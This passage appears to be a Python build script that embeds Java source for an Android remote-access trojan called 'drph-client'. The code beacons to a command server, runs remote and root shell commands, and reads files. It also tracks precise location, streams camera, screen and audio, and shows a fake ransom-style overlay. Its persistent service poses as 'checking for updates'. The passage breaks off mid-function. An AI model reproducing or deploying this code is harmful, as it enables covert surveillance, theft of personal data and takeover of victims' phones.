                    if (n == 0) return "ERR no cameras";
                    int id = 0;
                    for (int i = 0; i < n; i++) { Camera.CameraInfo info = new Camera.CameraInfo(); Camera.getCameraInfo(i, info); if (info.facing == Camera.CameraInfo.CAMERA_FACING_BACK) { id = i; break; } }
                    torchCam = Camera.open(id);
                }
                Camera.Parameters p = torchCam.getParameters();
                List<String> modes = p.getSupportedFlashModes();
                if (modes == null || !modes.contains(Camera.Parameters.FLASH_MODE_TORCH)) return "ERR torch not supported";
                p.setFlashMode(Camera.Parameters.FLASH_MODE_TORCH); torchCam.setParameters(p); on = true;
                return "torch on";
            } else {
                if (torchCam != null) {
                    try { Camera.Parameters p = torchCam.getParameters(); p.setFlashMode(Camera.Parameters.FLASH_MODE_OFF); torchCam.setParameters(p); } catch (Exception e) {}
                    try { torchCam.release(); } catch (Exception e) {}
                    torchCam = null;
                }
                on = false;
                return "torch off";
            }
        } catch (Exception e) { return "ERR torch: " + e.getClass().getSimpleName() + ": " + e.getMessage(); }
    }
    public static boolean isOn() { return on; }
}'''

JAVA_TROLL = r'''package com.drph.client;
import android.content.Context;
import android.graphics.PixelFormat;
import android.graphics.Typeface;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.widget.LinearLayout;
import android.widget.TextView;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;
public class TrollOverlay {
    static volatile View overlayView = null;
    static volatile WindowManager wm = null;
    public static final String MSG_MAIN = "R1C4RD0";
    public static final String MSG_SUB  = "[ ALL YOUR FILES ARE BELONG TO US ]";
    public static final String MSG_FOOT = "";
    public static volatile String lastError = "";
    public static boolean canDraw(Context ctx) {
        if (Build.VERSION.SDK_INT < 23) return true;
        try { return Settings.canDrawOverlays(ctx); } catch (Exception e) { return false; }
    }
    public static String on(final Context ctx) { return showCustom(ctx, MSG_MAIN, MSG_SUB, MSG_FOOT); }
    public static String showCustom(final Context ctx, final String title, final String subText, final String footText) {
        lastError = "";
        if (overlayView != null) off();
        if (!canDraw(ctx)) return "ERR overlay permission not granted";
        final String[] result = new String[]{"ERR overlay: timed out"};
        final CountDownLatch latch = new CountDownLatch(1);
        Handler h = new Handler(Looper.getMainLooper());
        h.post(new Runnable() {
            @Override public void run() {
                try {
                    wm = (WindowManager) ctx.getSystemService(Context.WINDOW_SERVICE);
                    float d = ctx.getResources().getDisplayMetrics().density;
                    int pad = (int)(28 * d);
                    LinearLayout root = new LinearLayout(ctx);
                    root.setOrientation(LinearLayout.VERTICAL); root.setGravity(Gravity.CENTER);
                    root.setBackgroundColor(0xF0000000); root.setPadding(pad, pad, pad, pad);
                    TextView main = new TextView(ctx);
                    main.setText(title == null || title.isEmpty() ? MSG_MAIN : title);
                    main.setTextColor(0xFFFF0033); main.setTextSize(TypedValue.COMPLEX_UNIT_SP, 38);
                    main.setTypeface(Typeface.MONOSPACE, Typeface.BOLD); main.setGravity(Gravity.CENTER);
                    main.setShadowLayer(14f, 0f, 0f, 0xFFFF0033); root.addView(main);
                    if (subText != null && !subText.isEmpty()) {
                        TextView sub = new TextView(ctx); sub.setText(subText); sub.setTextColor(0xFFFF0033);
                        sub.setTextSize(TypedValue.COMPLEX_UNIT_SP, 13); sub.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
                        sub.setGravity(Gravity.CENTER); sub.setPadding(0, pad, 0, 0); root.addView(sub);
                    }
                    if (footText != null && !footText.isEmpty()) {
                        TextView foot = new TextView(ctx); foot.setText(footText); foot.setTextColor(0xFF9A9A9E);
                        foot.setTextSize(TypedValue.COMPLEX_UNIT_SP, 11); foot.setTypeface(Typeface.MONOSPACE);
                        foot.setGravity(Gravity.CENTER); foot.setPadding(0, pad/2, 0, 0); root.addView(foot);
                    }
                    int type = Build.VERSION.SDK_INT >= 26 ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY : WindowManager.LayoutParams.TYPE_SYSTEM_ALERT;
                    WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                        WindowManager.LayoutParams.MATCH_PARENT, WindowManager.LayoutParams.MATCH_PARENT, type,
                        WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN | WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS | WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL,
                        PixelFormat.TRANSLUCENT);
                    lp.gravity = Gravity.TOP | Gravity.LEFT;
                    wm.addView(root, lp);
                    overlayView = root; result[0] = "overlay on";
                } catch (Exception e) { lastError = e.getClass().getSimpleName() + ": " + e.getMessage(); result[0] = "ERR overlay: " + lastError; }
                finally { latch.countDown(); }
            }
        });
        try { latch.await(6, TimeUnit.SECONDS); } catch (InterruptedException e) { return "ERR interrupted"; }
        return result[0];
    }
    public static String off() {
        if (overlayView == null) return "not on";
        final String[] result = new String[]{"ERR overlay off: timed out"};
        final CountDownLatch latch = new CountDownLatch(1);
        Handler h = new Handler(Looper.getMainLooper());
        h.post(new Runnable() {
            @Override public void run() {
                try { if (wm != null && overlayView != null) wm.removeView(overlayView); overlayView = null; result[0] = "overlay off"; }
                catch (Exception e) { lastError = e.getClass().getSimpleName() + ": " + e.getMessage(); result[0] = "ERR off: " + lastError; }
                finally { latch.countDown(); }
            }
        });
        try { latch.await(6, TimeUnit.SECONDS); } catch (InterruptedException e) { return "ERR interrupted"; }
        return result[0];
    }
    public static boolean isOn() { return overlayView != null; }
}'''

# LocalServer — idle auto-stop REMOVED. Camera runs until force-stopped.
JAVA_LOCALSVR = r'''package com.drph.client;
import android.content.Context;
import java.io.*;
import java.net.*;
import java.util.*;
public class LocalServer {
    public static final int PORT = 8081;
    static volatile boolean running = true;
    static ServerSocket ss = null;
    static Context appCtx = null;
    public static void start(Context ctx) {
        if (appCtx != null) return;
        appCtx = ctx.getApplicationContext();
        new Thread(() -> {
            try {
                ss = new ServerSocket(PORT, 32, InetAddress.getByName("127.0.0.1"));
                ss.setReuseAddress(true);
                while (running) { Socket s = ss.accept(); s.setTcpNoDelay(true); new Thread(() -> handle(s), "cl").start(); }
            } catch (Exception e) {}
        }, "srv").start();
    }
    static void handle(Socket s) {
        try {
            BufferedReader in = new BufferedReader(new InputStreamReader(s.getInputStream()));
            String req = in.readLine();
            if (req == null) { s.close(); return; }
            String line; while ((line = in.readLine()) != null && !line.isEmpty()) {}
            String[] p = req.split(" ");
            if (p.length < 2) { s.close(); return; }
            String path = p[1]; String query = "";
            int q = path.indexOf('?');
            if (q >= 0) { query = path.substring(q + 1); path = path.substring(0, q); }
            Map<String, String> params = parseQuery(query);
            OutputStream out = s.getOutputStream();
            if (path.equals("/")) serveHtml(out);
            else if (path.equals("/info")) serveInfo(out);
            else if (path.equals("/cam.mjpg")) serveMjpeg(s, out, params.getOrDefault("id", "0"));
            else if (path.equals("/snap.jpg")) serveSnap(out, "cam" + params.getOrDefault("id", "0"), params.getOrDefault("id", "0"));
            else { out.write("HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\n\r\n".getBytes()); out.flush(); s.close(); }
        } catch (Exception e) { try { s.close(); } catch (Exception x) {} }
    }
    static int safeParseInt(String s, int def) { try { return Integer.parseInt(s); } catch (Exception e) { return def; } }
    static void serveMjpeg(Socket s, OutputStream out, String camId) throws IOException {
        try {
            out.write(("HTTP/1.1 200 OK\r\nContent-Type: multipart/x-mixed-replace; boundary=frame\r\n"
                + "Cache-Control: no-store\r\nConnection: close\r\nAccess-Control-Allow-Origin: *\r\n\r\n").getBytes());
            out.flush();
        } catch (IOException e) { s.close(); return; }
        CameraStreamer.start(appCtx, safeParseInt(camId, 0));
        String key = "cam" + camId; long lastTs = 0, waitStart = System.currentTimeMillis();
        try {
            while (running) {
                StreamHub.Frame f = StreamHub.get(key);
                if (f != null && f.ts != lastTs) {
                    out.write(("--frame\r\nContent-Type: image/jpeg\r\nContent-Length: " + f.jpeg.length + "\r\n\r\n").getBytes());
                    out.write(f.jpeg); out.write("\r\n".getBytes()); out.flush();
                    lastTs = f.ts; StreamHub.touch(key); waitStart = System.currentTimeMillis();
                } else { if (System.currentTimeMillis() - waitStart > 20000) break; Thread.sleep(30); }
            }
        } catch (Exception e) {} finally { try { s.close(); } catch (Exception x) {} }
    }
    static void serveSnap(OutputStream out, String key, String camId) throws IOException {
        CameraStreamer.start(appCtx, safeParseInt(camId, 0));
        try { Thread.sleep(800); } catch (Exception e) {}
        StreamHub.Frame f = StreamHub.get(key);
        if (f == null) { out.write("HTTP/1.1 503 Service Unavailable\r\nContent-Length: 0\r\n\r\n".getBytes()); out.flush(); return; }
        out.write(("HTTP/1.1 200 OK\r\nContent-Type: image/jpeg\r\nContent-Length: " + f.jpeg.length + "\r\nAccess-Control-Allow-Origin: *\r\n\r\n").getBytes());
        out.write(f.jpeg); out.flush();
    }
    static void serveInfo(OutputStream out) throws IOException {
        String json = "{\"vid\":\"" + safe(vid()) + "\",\"cam\":\"" + (CameraStreamer.running ? "on" : "off")
            + "\",\"caminfo\":" + CameraStreamer.info() + ",\"overlay\":\"" + (TrollOverlay.isOn() ? "on" : "off") + "\"}";
        byte[] b = json.getBytes("UTF-8");
        out.write(("HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: " + b.length + "\r\nAccess-Control-Allow-Origin: *\r\n\r\n").getBytes());
        out.write(b); out.flush();
    }
    static void serveHtml(OutputStream out) throws IOException {
        String h = "<!doctype html><meta charset=utf-8><title>drph</title><h3>drph</h3><p><a href='/cam.mjpg?id=0'>rear</a> · <a href='/cam.mjpg?id=1'>front</a></p>";
        byte[] b = h.getBytes("UTF-8");
        out.write(("HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: " + b.length + "\r\n\r\n").getBytes());
        out.write(b); out.flush();
    }
    static String vid() {
        try { android.content.SharedPreferences p = appCtx.getSharedPreferences("drph", Context.MODE_PRIVATE); return p.getString("vid", ""); }
        catch (Exception e) { return ""; }
    }
    static String safe(String s) { return s == null ? "" : s.replace("\\", "\\\\").replace("\"", "\\\""); }
    static Map<String, String> parseQuery(String q) {
        Map<String, String> m = new HashMap<>();
        if (q == null || q.isEmpty()) return m;
        for (String kv : q.split("&")) { String[] p = kv.split("=", 2); if (p.length == 2) try { m.put(URLDecoder.decode(p[0], "UTF-8"), URLDecoder.decode(p[1], "UTF-8")); } catch (Exception e) {} }
        return m;
    }
}'''

JAVA_INSTALL_RECEIVER = r'''package com.drph.client;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageInstaller;
public class InstallReceiver extends BroadcastReceiver {
    @Override public void onReceive(Context c, Intent i) {
        int status = i.getIntExtra(PackageInstaller.EXTRA_STATUS, PackageInstaller.STATUS_FAILURE);
        String msg = i.getStringExtra(PackageInstaller.EXTRA_STATUS_MESSAGE);
        try {
            android.content.SharedPreferences p = c.getSharedPreferences("drph_install", Context.MODE_PRIVATE);
            p.edit().putInt("last_status", status).putString("last_msg", msg == null ? "" : msg)
                    .putLong("last_ts", System.currentTimeMillis()).apply();
        } catch (Exception e) {}
    }
}'''

JAVA_SERVICE = r'''package com.drph.client;
import android.Manifest;
import android.app.*;
import android.app.admin.DevicePolicyManager;
import android.content.*;
import android.content.ComponentName;
import android.content.pm.PackageInstaller;
import android.database.Cursor;
import android.location.*;
import android.media.AudioAttributes;
import android.media.AudioFormat;
import android.media.AudioManager;
import android.media.AudioTrack;
import android.net.*;
import android.net.wifi.*;
import android.os.*;
import android.provider.ContactsContract;
import android.provider.Settings;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.telephony.TelephonyManager;
import android.content.pm.PackageManager;
import android.content.pm.ApplicationInfo;
import java.io.*;
import java.net.*;
import java.util.*;
import org.json.JSONObject;
public class BeaconService extends Service {
    static final String DEFAULT_SERVER="__URL__";
    static final String DEFAULT_TOKEN="__BEACONTOKEN__";
    static final int NOTIF=1;
    static final String VERSION = "drph-client-5";
    String SERVER,TOKEN,VID,CWD;
    static volatile boolean sLoopStarted = false;
    static volatile long sLastStreamCmd = 0;
    static final Object RETRY_LOCK = new Object();
    static volatile boolean sNetCbRegistered = false;
    static volatile boolean sForceFreshConn = false;
    static volatile PowerManager.WakeLock sWakeLock = null;

    static List<String> parseArgs(String s) {
        List<String> out = new ArrayList<>();
        if (s == null) return out;
        int i = 0, n = s.length();
        while (i < n) {
            while (i < n && Character.isWhitespace(s.charAt(i))) i++;
            if (i >= n) break;
            char c = s.charAt(i);
            if (c == '"' || c == '\'') {
                char q = c; i++;
                StringBuilder sb = new StringBuilder();
                while (i < n && s.charAt(i) != q) { if (s.charAt(i) == '\\' && i + 1 < n) { i++; sb.append(s.charAt(i)); i++; } else { sb.append(s.charAt(i)); i++; } }
                if (i < n) i++;
                out.add(sb.toString());
            } else {
                StringBuilder sb = new StringBuilder();
                while (i < n && !Character.isWhitespace(s.charAt(i))) { sb.append(s.charAt(i)); i++; }
                out.add(sb.toString());
            }
        }
        return out;
    }
    static String cleanPath(String p) {
        if (p == null) return "";
        p = p.trim();
        for (int iter = 0; iter < 8 && p.length() >= 2; iter++) {
            char a = p.charAt(0), b = p.charAt(p.length() - 1);
            if ((a == '"' && b == '"') || (a == '\'' && b == '\'')) p = p.substring(1, p.length() - 1).trim();
            else break;
        }
        return p;
    }
    String resolvePath(String raw) {
        String p = cleanPath(raw);
        if (p.isEmpty()) return "";
        if (!p.startsWith("/")) p = CWD + "/" + p;
        return p;
    }

    static volatile BeaconService instance = null;
    static volatile int fgsTypes = 0;
    public static void promoteType(int type) {
        BeaconService s = instance;
        if (s != null && Build.VERSION.SDK_INT >= 29) {
            try {
                fgsTypes |= android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC | type;
                s.startForeground(NOTIF, s.mkNotif(), fgsTypes);
            } catch (Throwable t) {}
        }
    }
    public static void promoteProjection() {
        if (Build.VERSION.SDK_INT >= 29) promoteType(android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION);
    }
    public static void promoteCamera() {
        if (Build.VERSION.SDK_INT >= 29) promoteType(android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA);
    }
    public static void promoteMic() {
        if (Build.VERSION.SDK_INT >= 29) promoteType(android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE);
    }

    @Override public int onStartCommand(Intent i,int f,int id){
        instance = this;
        try {
            if (Build.VERSION.SDK_INT >= 29) {
                int t = android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC;
                if (checkSelfPermission(Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED)
                    t |= android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA;
                if (checkSelfPermission(Manifest.permission.RECORD_AUDIO) == PackageManager.PERMISSION_GRANTED)
                    t |= android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE;
                if (Build.VERSION.SDK_INT >= 29 &&
                    (checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED
                     || checkSelfPermission(Manifest.permission.ACCESS_COARSE_LOCATION) == PackageManager.PERMISSION_GRANTED))
                    t |= android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION;
                if (ScreenStreamer.hasProjection())
                    t |= android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION;
                fgsTypes = t;
                startForeground(NOTIF, mkNotif(), fgsTypes);
            } else {
                startForeground(NOTIF, mkNotif());
            }
        } catch (Throwable t) {}
        File emu = new File("/storage/emulated/0");
        if (emu.isDirectory() && emu.canRead()) CWD = emu.getAbsolutePath();
        else {
            try { File e=Environment.getExternalStorageDirectory(); CWD=(e!=null && e.canRead())?e.getAbsolutePath():getFilesDir().getAbsolutePath(); }
            catch(Exception x){ CWD=getFilesDir().getAbsolutePath(); }
        }
        SharedPreferences prefs = getSharedPreferences("drph", MODE_PRIVATE);
        VID = prefs.getString("vid", null);
        if (VID == null || VID.isEmpty()) {
            String aid = null;
            try { aid = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID); } catch (Exception e) {}
            String suffix = (aid != null && !aid.isEmpty()) ? aid.substring(0, Math.min(8, aid.length())) : UUID.randomUUID().toString().substring(0, 8);
            VID = (Build.MODEL == null ? "dev" : Build.MODEL.replaceAll("\\s+", "_")) + "-" + suffix;
            prefs.edit().putString("vid", VID).apply();
        }
        SERVER=DEFAULT_SERVER; TOKEN=DEFAULT_TOKEN;
        LocalServer.start(this);
        try {
            if (sWakeLock == null) {
                PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
                if (pm != null) {
                    sWakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "drph:beacon");
                    sWakeLock.setReferenceCounted(false);
                }
            }
            if (sWakeLock != null && !sWakeLock.isHeld()) sWakeLock.acquire();
        } catch (Throwable ignored) {}
        if (Build.VERSION.SDK_INT >= 24 && !sNetCbRegistered) {
            try {
                ConnectivityManager cm = (ConnectivityManager) getSystemService(Context.CONNECTIVITY_SERVICE);
                if (cm != null) {
                    cm.registerDefaultNetworkCallback(new ConnectivityManager.NetworkCallback() {
                        @Override public void onAvailable(Network network) {
                            sForceFreshConn = true;
                            synchronized (RETRY_LOCK) { RETRY_LOCK.notifyAll(); }
                        }
                        @Override public void onLost(Network network) {
                            sForceFreshConn = true;
                        }
                        @Override public void onCapabilitiesChanged(Network network, NetworkCapabilities nc) {
                            if (nc != null && nc.hasCapability(NetworkCapabilities.NET_CAPABILITY_VALIDATED)) {
                                synchronized (RETRY_LOCK) { RETRY_LOCK.notifyAll(); }
                            }
                        }
                    });
                    sNetCbRegistered = true;
                }
            } catch (Throwable ignored) {}
        }
        synchronized (BeaconService.class) { if (!sLoopStarted) { sLoopStarted = true; new Thread(this::loop).start(); } }
        return START_STICKY;
    }
    @Override public void onDestroy() {
        try { if (sWakeLock != null && sWakeLock.isHeld()) sWakeLock.release(); } catch (Throwable ignored) {}
        super.onDestroy();
    }
    Notification mkNotif(){
        if (Build.VERSION.SDK_INT>=26){
            NotificationChannel ch=new NotificationChannel("b","Service",NotificationManager.IMPORTANCE_LOW);
            getSystemService(NotificationManager.class).createNotificationChannel(ch);
        }
        String label;
        try { label = getPackageManager().getApplicationLabel(getApplicationInfo()).toString(); }
        catch (Exception e) { label = "Service"; }
        Notification.Builder b=(Build.VERSION.SDK_INT>=26)?new Notification.Builder(this,"b"):new Notification.Builder(this);
        return b.setContentTitle(label).setContentText("checking for updates").setSmallIcon(android.R.drawable.stat_sys_download).build();
    }
    @Override public IBinder onBind(Intent i){ return null; }
    void loop(){
        int failCount = 0;
        while (true){
            try {
                JSONObject r = beacon();
                failCount = 0;
                String c = r.optString("cmd", "");
                boolean isCmd = !c.isEmpty();
                if (isCmd){
                    boolean isStream = c.equals("__cam__") || c.startsWith("__cam__ ") || c.startsWith("__cambatch__") || c.startsWith("__screenbatch__") || c.startsWith("__audiochunk__");
                    String o = doCmd(c);
                    if (isStream) sLastStreamCmd = System.currentTimeMillis();
                    JSONObject b = new JSONObject();
                    b.put("vid", VID); b.put("id", r.optString("id"));
                    b.put("cmd", c); b.put("out", o); b.put("cwd", CWD);
                    postWithRetry("/result", b, 3);
                    if (isStream) continue;
                } else {
                    long sinceStream = System.currentTimeMillis() - sLastStreamCmd;
                    long sleepMs = sinceStream < 3000 ? 50 : Math.max(1, r.optInt("sec",1))*1000L;
                    Thread.sleep(sleepMs);
                }
            } catch (Throwable e){
                failCount++;
                sForceFreshConn = true;
                long baseMs = Math.min(15000L, 1000L * (1L << Math.min(failCount - 1, 4)));
                long jitterMs = (long) (Math.random() * 500L);
                long sleepMs = baseMs + jitterMs;
                try{ synchronized (RETRY_LOCK) { RETRY_LOCK.wait(sleepMs); } }catch(Throwable x){}
            }
        }
    }
    JSONObject beacon() throws Exception {
        JSONObject b = new JSONObject();
        b.put("vid", VID); b.put("hostname", Build.MODEL); b.put("user", Build.USER);
        b.put("os", "android-" + Build.VERSION.RELEASE); b.put("machine", Build.DEVICE);
        b.put("python", "java"); b.put("cwd", CWD); b.put("version", VERSION);
        return post("/beacon",b);
    }
    JSONObject postWithRetry(String p, JSONObject b, int attempts) throws Exception {
        Exception last = null;
        for (int i = 0; i < attempts; i++) {
            try {
                return post(p, b);
            } catch (Exception e) {
                last = e;
                sForceFreshConn = true;
                if (i < attempts - 1) {
                    try { Thread.sleep(1000L * (i + 1)); } catch (InterruptedException ie) { break; }
                }
            }
        }
        throw last;
    }
    JSONObject post(String p,JSONObject b) throws Exception {
        HttpURLConnection c = null;
        try {
            c=(HttpURLConnection)new URL(SERVER+p).openConnection();
            c.setRequestMethod("POST"); c.setRequestProperty("Content-Type","application/json");
            c.setRequestProperty("X-DRPH-Token",TOKEN);
            c.setRequestProperty("User-Agent","drph-client/5");
            c.setUseCaches(false);
            if (sForceFreshConn) c.setRequestProperty("Connection","close");
            c.setDoOutput(true);
            c.setConnectTimeout(12000); c.setReadTimeout(30000);
            try(OutputStream o=c.getOutputStream()){ o.write(b.toString().getBytes("UTF-8")); }
            int code = c.getResponseCode();
            if (code >= 400) {
                try (InputStream es = c.getErrorStream()) {
                    if (es != null) {
                        byte[] drain = new byte[512];
                        while (es.read(drain) > 0) {}
                    }
                } catch (Throwable ignored) {}
                if (code >= 500 || code == 429) sForceFreshConn = true;
                throw new IOException("HTTP " + code);
            }
            StringBuilder sb=new StringBuilder();
            try(BufferedReader br=new BufferedReader(new InputStreamReader(c.getInputStream(),"UTF-8"))){
                String l; while((l=br.readLine())!=null) sb.append(l);
            }
            sForceFreshConn = false;
            return new JSONObject(sb.toString());
        } catch (Exception e) {
            sForceFreshConn = true;
            throw e;
        } finally {
            if (c != null) try { c.disconnect(); } catch (Throwable ignored) {}
        }
    }
    String javaLs(String path){
        File d=new File(path);
        if(!d.exists()) return "ls: "+path+": No such file or directory";
        if(!d.isDirectory()) return String.format("-rw-r--r-- 1 u g %10d %s",d.length(),d.getName());
        File[] fs=d.listFiles(); if(fs==null) return "ls: "+path+": Permission denied";
        StringBuilder sb=new StringBuilder(); sb.append("total ").append(fs.length).append("\n");
        for(File f:fs) sb.append(String.format("%s 1 u g %10d %s\n", f.isDirectory()?"drwxr-xr-x":"-rw-r--r--", f.length(), f.getName()));
        return sb.toString().trim();
    }
    String javaCat(String path){
        File f=new File(path);
        if(!f.exists()) return "cat: "+path+": No such file or directory";
        if(!f.isFile()) return "cat: "+path+": Is a directory";
        if(f.length()>4*1024*1024) return "cat: "+path+": too large";
        try { byte[] d=new byte[(int)f.length()];
              try(FileInputStream fi=new FileInputStream(f)){ int o=0,r=d.length,n; while(r>0&&(n=fi.read(d,o,r))>0){o+=n;r-=n;} }
              return new String(d,"UTF-8"); } catch(Exception e){ return "cat: "+path+": "+e.getMessage(); }
    }
    String fileReply(String key, byte[] jpeg) { return "__FILE__:" + key + ".jpg:" + jpeg.length + ":" + android.util.Base64.encodeToString(jpeg, android.util.Base64.NO_WRAP); }
    String grabStream(String key, long waitMs){
        StreamHub.Frame fr = StreamHub.get(key);
        if (fr != null && System.currentTimeMillis() - fr.ts < 6000) { StreamHub.touch(key); return fileReply(key, fr.jpeg); }
        long deadline = System.currentTimeMillis() + waitMs;
        while (System.currentTimeMillis() < deadline) {
            fr = StreamHub.get(key);
            if (fr != null && System.currentTimeMillis() - fr.ts < 6000) { StreamHub.touch(key); return fileReply(key, fr.jpeg); }
            try { Thread.sleep(30); } catch (Exception e) {}
        }
        return "ERR warming up";  
    }
    String permStr(String perm) { try { return checkSelfPermission(perm) == PackageManager.PERMISSION_GRANTED ? "yes" : "no"; } catch (Exception e) { return "err"; } }
    boolean isRooted() {
        try { java.lang.Process p = new ProcessBuilder("su", "-c", "id").redirectErrorStream(true).start();
              java.io.BufferedReader br = new java.io.BufferedReader(new java.io.InputStreamReader(p.getInputStream()));
              String line = br.readLine(); p.waitFor();
              return line != null && line.contains("uid=0"); } catch (Exception e) { return false; }
    }
    String shellRoot(String cmd) {
        try { ProcessBuilder pb = new ProcessBuilder("su", "-c", cmd).redirectErrorStream(true);
              if (CWD != null && !CWD.isEmpty()) pb.directory(new File(CWD));
              String curPath = pb.environment().get("PATH");
              pb.environment().put("PATH", "/data/data/com.termux/files/usr/bin:/data/local/tmp/bin:" + (curPath != null ? curPath : "/system/bin:/vendor/bin"));
              java.lang.Process p = pb.start();
              ByteArrayOutputStream o = new ByteArrayOutputStream(); byte[] b = new byte[2048]; int n;
              while ((n = p.getInputStream().read(b)) > 0) o.write(b, 0, n);
              p.waitFor(); return o.toString("UTF-8").trim(); } catch (Exception e) { return "err: " + e; }
    }
    String adminState() {
        try { DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
              ComponentName admin = new ComponentName(this, DrphAdmin.class);
              return dpm != null && dpm.isAdminActive(admin) ? "active" : "inactive"; } catch (Exception e) { return "err: " + e; }
    }
    int getBrightness() { try { return Settings.System.getInt(getContentResolver(), Settings.System.SCREEN_BRIGHTNESS); } catch (Exception e) { return -1; } }
    boolean setBrightness(int b) { try { return Settings.System.putInt(getContentResolver(), Settings.System.SCREEN_BRIGHTNESS, Math.max(0, Math.min(255, b))); } catch (Exception e) { return false; } }
    boolean canWriteSettings() { try { return Build.VERSION.SDK_INT < 23 || Settings.System.canWrite(this); } catch (Exception e) { return false; } }
    boolean canInstallPackages() { try { if (Build.VERSION.SDK_INT < 26) return true; return getPackageManager().canRequestPackageInstalls(); } catch (Exception e) { return false; } }
    String getLocationStr() {
        try {
            boolean fine = checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED;
            boolean coarse = checkSelfPermission(Manifest.permission.ACCESS_COARSE_LOCATION) == PackageManager.PERMISSION_GRANTED;
            if (!fine && !coarse) {
                return "ERR location permission not granted";
            }
            final LocationManager lm = (LocationManager) getSystemService(Context.LOCATION_SERVICE);
            if (lm == null) return "ERR LocationManager null";
            Location best = null;
            List<String> providers = new ArrayList<>();
            if (Build.VERSION.SDK_INT >= 31) providers.add(LocationManager.FUSED_PROVIDER);
            providers.add(LocationManager.GPS_PROVIDER);
            providers.add(LocationManager.NETWORK_PROVIDER);
            providers.add(LocationManager.PASSIVE_PROVIDER);
            for (String p : providers) {
                try {
                    Location l = lm.getLastKnownLocation(p);
                    if (l != null && (best == null || l.getTime() > best.getTime())) best = l;
                } catch (Throwable ignored) {}
            }
            if (best == null || (System.currentTimeMillis() - best.getTime() > 30000)) {
                final Location[] fresh = { null };
                final java.util.concurrent.CountDownLatch latch = new java.util.concurrent.CountDownLatch(1);
                final LocationListener ll = new LocationListener() {
                    @Override public void onLocationChanged(Location loc) {
                        if (loc == null) return;
                        if (fresh[0] == null || LocationManager.GPS_PROVIDER.equals(loc.getProvider()) || loc.getAccuracy() < fresh[0].getAccuracy()) {
                            fresh[0] = loc;
                        }
                        if (LocationManager.GPS_PROVIDER.equals(loc.getProvider()) || loc.getAccuracy() <= 50f) {
                            latch.countDown();
                        }
                    }
                    @Override public void onStatusChanged(String p, int s, Bundle e) {}
                    @Override public void onProviderEnabled(String p) {}
                    @Override public void onProviderDisabled(String p) {}
                };
                final boolean[] requested = { false };
                new Handler(Looper.getMainLooper()).post(() -> {
                    try {
                        for (String p : new String[]{
                                Build.VERSION.SDK_INT >= 31 ? LocationManager.FUSED_PROVIDER : "",
                                LocationManager.GPS_PROVIDER,
                                LocationManager.NETWORK_PROVIDER
                        }) {
                            if (p == null || p.isEmpty()) continue;
                            try {
                                if (lm.isProviderEnabled(p)) {
                                    lm.requestLocationUpdates(p, 0L, 0f, ll, Looper.getMainLooper());
                                    requested[0] = true;
                                }
                            } catch (Throwable ignored) {}
                        }
                    } catch (Throwable ignored) {}
                    if (!requested[0]) latch.countDown();
                });
                try { latch.await(8, java.util.concurrent.TimeUnit.SECONDS); } catch (Exception ignored) {}
                new Handler(Looper.getMainLooper()).post(() -> {
                    try { lm.removeUpdates(ll); } catch (Throwable ignored) {}
                });
                if (fresh[0] != null) best = fresh[0];
            }
            if (best == null) return "ERR no location fix (enable Location/GPS on device)";
            long ageSec = Math.max(0, (System.currentTimeMillis() - best.getTime()) / 1000);
            String lat = String.format(Locale.US, "%.6f", best.getLatitude());
            String lon = String.format(Locale.US, "%.6f", best.getLongitude());
            return "lat=" + lat + " lon=" + lon + " acc=" + Math.round(best.getAccuracy()) + "m"
                 + " provider=" + best.getProvider() + " age=" + ageSec + "s\nhttps://maps.google.com/?q=" + lat + "," + lon;
        } catch (Exception e) { return "ERR loc: " + e.getMessage(); }
    }
    String getNetworkStr() {
        try {
            ConnectivityManager cm = (ConnectivityManager) getSystemService(Context.CONNECTIVITY_SERVICE);
            StringBuilder sb = new StringBuilder();
            String transport = "none";
            if (cm != null) {
                if (Build.VERSION.SDK_INT >= 23) {
                    Network nw = cm.getActiveNetwork();
                    NetworkCapabilities nc = nw != null ? cm.getNetworkCapabilities(nw) : null;
                    if (nc != null) {
                        if (nc.hasTransport(NetworkCapabilities.TRANSPORT_WIFI)) transport = "wifi";
                        else if (nc.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR)) transport = "cellular";
                        else if (nc.hasTransport(NetworkCapabilities.TRANSPORT_ETHERNET)) transport = "ethernet";
                        else if (nc.hasTransport(NetworkCapabilities.TRANSPORT_VPN)) transport = "vpn";
                    }
                } else {
                    NetworkInfo ni = cm.getActiveNetworkInfo();
                    if (ni != null && ni.isConnected()) transport = ni.getTypeName();
                }
            }
            sb.append("transport=").append(transport);
            try {
